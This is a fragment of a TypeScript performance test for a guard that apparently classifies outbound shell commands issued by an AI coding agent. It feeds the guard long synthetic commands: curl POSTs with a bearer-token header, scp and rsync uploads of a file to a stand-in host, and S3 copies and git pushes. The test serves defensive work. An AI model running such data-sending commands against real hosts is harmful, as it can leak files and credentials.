    folders: `${fill("cd a && ")}gh pr comment 7 --body done`,
    writers: `${fill("cp a b; ")} gh pr comment 7 --body done`,
    pipes: `gh pr comment 7 --body done ${fill("| cat ")}`,
    background: fill("git push origin a & "),
    "a long path": `gh pr comment 7 --body-file ${fill("a/../")}body.md`,
    "a long address": `curl -d x 'https://a.test/${fill("a=b&")}'`,
    "a long query": `curl -d x 'https://a.test/?${fill("a=b&")}'`,
    headers: `curl -d x ${fill("-H 'a: b' ")} https://a.test/x`,
    "a long branch": `git push origin ${fill("a/b.")}`,
    graphql: `gh api graphql -f query='${fill("query a { b } ")}'`,
    "graphql braces": `gh api graphql -f query='${fill("{ ")}'`,
    "graphql comments": `gh api graphql -f query='${fill("# a\n\"\"\" ")}'`,
    "rsync options": `rsync ${fill("-a ")} body.md host.test:/x`,
    "options after a file": `scp body.md ${fill("-q ")} host.test:/x`,
    "tokens in headers": `curl -d x ${fill("-H 'a: b' ")} -H "Authorization: Bearer $TOKEN" https://a.test/x`,
    "open quotes before a token": `curl ${fill(`-H 'a"b' `)} -d x -H "$T" https://a.test/x`,
    "a long variable": `curl -d x -H "a: $${fill("a")}" https://a.test/x`,
    "a long flag": `curl -${fill("sS")} -d x https://a.test/x`,
    "scp files": `scp ${fill("body.md ")} host.test:/x`,
    uploads: fill("aws s3 cp a s3://b/c; "),
    httpie: `http POST a.test ${fill("a=b ")}`,
  };
  const items = (command: string) => ({ harness: "claude-code", flavor: "claude" as const, tool_name: "Bash", tool_input: { command }, cwd: w.repo, items: [{ kind: "shell" as const, target: command }] });
  const slow: string[] = [];
  for (const [name, command] of Object.entries(long)) {
    const from = process.cpuUsage();
    const input = items(command);
    sealCalls(classifyOutbound(input), { home: null, env: {} }, input);
    const used = process.cpuUsage(from);
    const ms = Math.round((used.user + used.system) / 1000);
    if (ms > 1500) slow.push(`${name}: ${ms} ms`);
  }
  assert.deepEqual(slow, []);
  setGuardVerifier(null);
});
